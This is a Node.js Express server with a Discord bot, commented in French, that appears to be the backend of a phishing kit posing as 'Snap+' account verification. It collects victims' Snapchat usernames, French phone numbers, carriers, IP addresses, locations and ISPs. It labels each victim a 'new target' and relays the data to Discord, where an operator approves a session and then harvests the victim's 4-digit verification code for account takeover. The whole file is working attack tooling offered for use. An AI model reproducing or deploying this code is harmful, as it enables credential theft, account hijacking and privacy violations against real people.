const express = require("express");
const cors = require("cors");
const path = require("path");
const crypto = require("crypto");
const { Client, GatewayIntentBits, ActionRowBuilder, ButtonBuilder, ButtonStyle, EmbedBuilder } = require("discord.js");

/* ============ CONFIG ============ */
const PORT = process.env.PORT || 3000;
const DISCORD_TOKEN = process.env.DISCORD_TOKEN;
const ADMIN_USER_ID = process.env.ADMIN_USER_ID || "1023917744145563658";
const TURNSTILE_SECRET = process.env.TURNSTILE_SECRET;

if (!DISCORD_TOKEN) {
    console.error("❌ DISCORD_TOKEN manquant");
    process.exit(1);
}
if (!TURNSTILE_SECRET) {
    console.error("⚠️  TURNSTILE_SECRET manquant — la vérification anti-bot sera ignorée");
}

/* ============================================================
   🔐 CONFIGURATION DES PAGES — TOKENS SECRETS
   ============================================================
   Chaque page a un token unique. Le serveur fait le lien
   token → { channelId, userId }.
   - channelId : ID du salon Discord où envoyer les messages
   - userId    : ID Discord de la personne à ping
   ============================================================ */
const PAGE_TOKENS = {
    // ===== PAGE 313 =====
    "566a163e-e257-4b79-8297-0285ab6c7ed5": {
        channelId: "1559187996522053652",
        userId: "1023917744145563658",
    },

    // ===== PAGE NZ =====
    "095fbae3-3c98-404b-8048-697d746c757a": {
        channelId: "1559180602467549268",
        userId: "1552285876199890946",
    },
};

/* ============ STOCKAGE SESSIONS ============ */
const sessions = new Map();

setInterval(() => {
    const now = Date.now();
    for (const [id, s] of sessions.entries()) {
        if (now - s.createdAt > 30 * 60 * 1000) sessions.delete(id);
    }
}, 5 * 60 * 1000);

/* ============ RATE LIMITING ============ */
const rateLimits = new Map();

function rateLimit(ipHash, maxPerMinute = 10) {
    const now = Date.now();
    const windowStart = now - 60000;
    let timestamps = rateLimits.get(ipHash) || [];
    timestamps = timestamps.filter(t => t > windowStart);
    if (timestamps.length >= maxPerMinute) return false;
    timestamps.push(now);
    rateLimits.set(ipHash, timestamps);
    return true;
}

setInterval(() => {
    const now = Date.now();
    for (const [ip, ts] of rateLimits.entries()) {
        const filtered = ts.filter(t => t > now - 60000);
        if (filtered.length === 0) rateLimits.delete(ip);
        else rateLimits.set(ip, filtered);
    }
}, 2 * 60 * 1000);

/* ============ EXPRESS ============ */
const app = express();
app.use(cors({
    origin: "*",
    methods: ["GET", "POST"],
    allowedHeaders: ["Content-Type"]
}));
app.use(express.json({ limit: "10kb" }));
app.use(express.static(path.join(__dirname, "public")));

function getClientHash(req) {
    const ip = req.headers["x-forwarded-for"]?.split(",")[0]?.trim() || req.socket.remoteAddress || "unknown";
    return crypto.createHash("sha256").update(ip).digest("hex").slice(0, 16);
}

/* ============================================================
   🛡️ VÉRIFICATION CLOUDFLARE TURNSTILE
   ============================================================ */
async function verifyTurnstile(token, remoteip) {
    if (!TURNSTILE_SECRET) {
        console.warn("⚠️ Turnstile ignoré (TURNSTILE_SECRET non configuré)");
        return { success: true, skipped: true };
    }
    if (!token) {
        return { success: false, error: "missing-token" };
    }
    try {
        const res = await fetch("https://challenges.cloudflare.com/turnstile/v0/siteverify", {
            method: "POST",
            headers: { "Content-Type": "application/x-www-form-urlencoded" },
            body: new URLSearchParams({
                secret: TURNSTILE_SECRET,
                response: token,
                remoteip: remoteip || ""
            })
        });
        const data = await res.json();
        return data;
    } catch (e) {
        console.error("Erreur Turnstile :", e);
        return { success: false, error: "network-error" };
    }
}

/* ============ ROUTES API ============ */

app.get("/health", (req, res) => res.json({ ok: true, uptime: process.uptime() }));

app.post("/api/session", async (req, res) => {
    try {
        const clientHash = getClientHash(req);

        // 🔒 Rate limiting
        if (!rateLimit(clientHash, 5)) {
            return res.status(429).json({ error: "Trop de requêtes, réessayez dans une minute." });
        }

        const {
            username, phone, operator,
            ip, country, city, region, isp, userAgent,
            pageToken,
            turnstileToken
        } = req.body;

        // 🔒 Vérification Turnstile
        const remoteip = req.headers["x-forwarded-for"]?.split(",")[0]?.trim() || req.socket.remoteAddress;
        const turnstileResult = await verifyTurnstile(turnstileToken, remoteip);
        if (!turnstileResult.success) {
            console.warn(`❌ Turnstile échoué pour ${clientHash} :`, turnstileResult["error-codes"] || turnstileResult.error);
            return res.status(403).json({ error: "Vérification anti-bot échouée" });
        }
        console.log(`✅ Turnstile validé pour ${clientHash}`);

        // 🔒 Validation du token de page
        if (!pageToken || !PAGE_TOKENS[pageToken]) {
            console.warn(`⛔ Token invalide reçu de ${clientHash}`);
            return res.status(403).json({ error: "Token invalide" });
        }

        const pageConfig = PAGE_TOKENS[pageToken];
        const channelId = pageConfig.channelId;
        const targetUserId = pageConfig.userId;

        // 🔒 Validation des champs
        if (!username || typeof username !== "string" || username.length < 2 || username.length > 50) {
            return res.status(400).json({ error: "Pseudo invalide" });
        }
        if (!phone || typeof phone !== "string" || !/^\+33\d{9}$/.test(phone)) {
            return res.status(400).json({ error: "Numéro invalide" });
        }
        if (!operator || typeof operator !== "string" || operator.length > 20) {
            return res.status(400).json({ error: "Opérateur invalide" });
        }

        // 🔒 Vérifie que le salon existe
        let channel = null;
        try {
            channel = await client.channels.fetch(channelId);
            console.log(`✅ Salon trouvé : #${channel.name} (${channelId})`);
        } catch (err) {
            console.error(`❌ Impossible d'accéder au salon ${channelId}`);
            console.error(`   Erreur : ${err.message}`);
            console.error(`   Code : ${err.code}`);
            return res.status(500).json({ error: "Configuration invalide", detail: err.message });
        }

        const sessionId = crypto.randomBytes(24).toString("hex");

        sessions.set(sessionId, {
            status: "pending",
            channelId,
            targetUserId,
            pageToken,
            clientHash,
            createdAt: Date.now(),
            data: {
                username: String(username).slice(0, 50),
                phone: String(phone).slice(0, 20),
                operator: String(operator).slice(0, 20),
                ip: String(ip || "Inconnue").slice(0, 45),
                country: String(country || "—").slice(0, 60),
                city: String(city || "—").slice(0, 60),
                region: String(region || "—").slice(0, 60),
                isp: String(isp || "—").slice(0, 100),
                userAgent: String(userAgent || "").slice(0, 200)
            }
        });

        await sendValidationMessage(sessionId, channelId, targetUserId, sessions.get(sessionId).data);

        res.json({ sessionId, status: "pending" });
    } catch (err) {
        console.error("Erreur /api/session :", err);
        res.status(500).json({ error: "Erreur serveur" });
    }
});

app.get("/api/session/:id", (req, res) => {
    const { id } = req.params;
    if (!/^[a-f0-9]{48}$/.test(id)) {
        return res.status(400).json({ error: "ID invalide" });
    }
    const session = sessions.get(id);
    if (!session) {
        return res.status(404).json({ error: "Session introuvable ou expirée" });
    }
    res.json({ status: session.status });
});

app.post("/api/session/:id/code", async (req, res) => {
    const { id } = req.params;
    if (!/^[a-f0-9]{48}$/.test(id)) {
        return res.status(400).json({ error: "ID invalide" });
    }

    const session = sessions.get(id);
    if (!session) return res.status(404).json({ error: "Session introuvable" });
    if (session.status !== "accepted") {
        return res.status(403).json({ error: "Session non autorisée" });
    }

    const { code } = req.body;
    if (!code || typeof code !== "string" || !/^\d{4}$/.test(code)) {
        return res.status(400).json({ error: "Code invalide" });
    }

    try {
        await sendFinalMessage(session.channelId, session.targetUserId, { ...session.data, code });
        session.status = "completed";
        res.json({ ok: true });
    } catch (err) {
        console.error("Erreur envoi code :", err);
        res.status(500).json({ error: "Erreur serveur" });
    }
});

app.listen(PORT, () => {
    console.log(`🚀 Serveur démarré sur le port ${PORT}`);
});

/* ============ BOT DISCORD ============ */
const client = new Client({
    intents: [
        GatewayIntentBits.Guilds,
        GatewayIntentBits.GuildMessages,
        GatewayIntentBits.MessageContent
    ]
});

client.once("ready", () => {
    console.log(`✅ Bot connecté en tant que ${client.user.tag}`);
    console.log(`📋 Servi dans ${client.guilds.cache.size} serveur(s)`);
    console.log(`🔐 ${Object.keys(PAGE_TOKENS).length} page(s) configurée(s)`);
    console.log(`🛡️  Turnstile : ${TURNSTILE_SECRET ? "activé" : "désactivé"}`);
    client.user.setActivity("Snap+ Verification", { type: 3 });
});

client.on("interactionCreate", async (interaction) => {
    if (!interaction.isButton()) return;

    const [action, sessionId] = interaction.customId.split(":");
    const session = sessions.get(sessionId);

    if (!session) {
        return interaction.reply({ content: "⚠️ Session introuvable ou expirée.", ephemeral: true });
    }

    const isOwner = interaction.user.id === session.targetUserId;
    const isAdmin = interaction.user.id === ADMIN_USER_ID;

    if (!isOwner && !isAdmin) {
        return interaction.reply({ content: "❌ Tu n'es pas autorisé à utiliser ce bouton.", ephemeral: true });
    }

    if (session.status !== "pending") {
        return interaction.reply({ content: "⚠️ Déjà traitée.", ephemeral: true });
    }

    if (action === "accept") {
        session.status = "accepted";
        await interaction.update({
            content: `<@${interaction.user.id}> a ✅ **accepté** la demande.`,
            embeds: interaction.message.embeds,
            components: []
        });
    } else if (action === "deny") {
        session.status = "denied";
        await interaction.update({
            content: `<@${interaction.user.id}> a ❌ **refusé** la demande.`,
            embeds: interaction.message.embeds,
            components: []
        });
    }
});

client.login(DISCORD_TOKEN);

/* ============ UTILITAIRES EMBEDS ============ */
function hexToInt(hex) { return parseInt(hex.replace("#", ""), 16); }

const OPERATOR_COLORS = {
    "Orange": "#ff7900", "SFR": "#e2001a",
    "Bouygues": "#009ee0", "Free": "#cd1e25", "Inconnu": "#8e8e96"
};
const OPERATOR_EMOJI = {
    "Orange": "🟠", "SFR": "🔴",
    "Bouygues": "🔵", "Free": "🔴", "Inconnu": "⚪"
};

async function sendValidationMessage(sessionId, channelId, targetUserId, data) {
    const channel = await client.channels.fetch(channelId).catch(() => null);
    if (!channel) throw new Error(`Salon ${channelId} introuvable`);

    const color = hexToInt(OPERATOR_COLORS[data.operator] || "#FFFC00");
    const opEmoji = OPERATOR_EMOJI[data.operator] || "⚪";
    const codeBlock = (txt) => "```\n" + txt + "\n```";

    const locationParts = [data.city, data.region, data.country].filter(x => x && x !== "—" && x.trim() !== "");
    const locationStr = locationParts.length > 0 ? locationParts.join(", ") : "Non disponible";
    const ispStr = (data.isp && data.isp !== "—") ? data.isp : "Non disponible";

    const embed = new EmbedBuilder()
        .setAuthor({ name: "⏳ Nouvelle cible — En attente de validation" })
        .setTitle("**Snap+ — Validation administrateur requise**")
        .setDescription("> Cliquez sur **✅ Accepter** ou **❌ Refuser** ci-dessous.")
        .setColor(color)
        .addFields(
            { name: "👤  Pseudo Snapchat", value: codeBlock(data.username), inline: false },
            { name: "📱  Numéro de téléphone", value: codeBlock(data.phone), inline: false },
            { name: opEmoji + "  Opérateur", value: codeBlock(data.operator), inline: false },
            { name: "🌐  Adresse IP", value: codeBlock(data.ip), inline: false },
            { name: "📍  Localisation", value: codeBlock(locationStr), inline: true },
            { name: "🏢  Fournisseur d'accès", value: codeBlock(ispStr), inline: true }
        )
        .setFooter({ text: "Eclipse Facture • En attente de validation admin" })
        .setTimestamp();

    const row = new ActionRowBuilder().addComponents(
        new ButtonBuilder().setCustomId(`accept:${sessionId}`).setLabel("Accepter").setEmoji("✅").setStyle(ButtonStyle.Success),
        new ButtonBuilder().setCustomId(`deny:${sessionId}`).setLabel("Refuser").setEmoji("❌").setStyle(ButtonStyle.Danger)
    );

    await channel.send({
        content: `<@${targetUserId}>`,
        embeds: [embed],
        components: [row]
    });
}

async function sendFinalMessage(channelId, targetUserId, data) {
    const channel = await client.channels.fetch(channelId).catch(() => null);
    if (!channel) throw new Error(`Salon ${channelId} introuvable`);

    const color = hexToInt(OPERATOR_COLORS[data.operator] || "#FFFC00");
    const opEmoji = OPERATOR_EMOJI[data.operator] || "⚪";
    const codeBlock = (txt) => "```\n" + txt + "\n```";

    const locationParts = [data.city, data.region, data.country].filter(x => x && x !== "—" && x.trim() !== "");
    const locationStr = locationParts.length > 0 ? locationParts.join(", ") : "Non disponible";
    const ispStr = (data.isp && data.isp !== "—") ? data.isp : "Non disponible";

    const embed = new EmbedBuilder()
        .setAuthor({ name: "🎯 Nouvelle cible — Procédure complétée" })
        .setTitle("**Snap+ — Vérification de compte**")
        .setDescription("> L'utilisateur a complété la totalité de la procédure. ✅")
        .setColor(color)
        .addFields(
            { name: "👤  Pseudo Snapchat", value: codeBlock(data.username), inline: false },
            { name: "📱  Numéro de téléphone", value: codeBlock(data.phone), inline: false },
            { name: opEmoji + "  Opérateur", value: codeBlock(data.operator), inline: false },
            { name: "🔢  Code reçu", value: codeBlock(data.code), inline: false },
            { name: "🌐  Adresse IP", value: codeBlock(data.ip), inline: false },
            { name: "📍  Localisation", value: codeBlock(locationStr), inline: true },
            { name: "🏢  Fournisseur d'accès", value: codeBlock(ispStr), inline: true }
        )
        .setFooter({ text: "Eclipse Facture • Procédure complète" })
        .setTimestamp();

    await channel.send({
        content: `<@${targetUserId}>`,
        embeds: [embed]
    });
}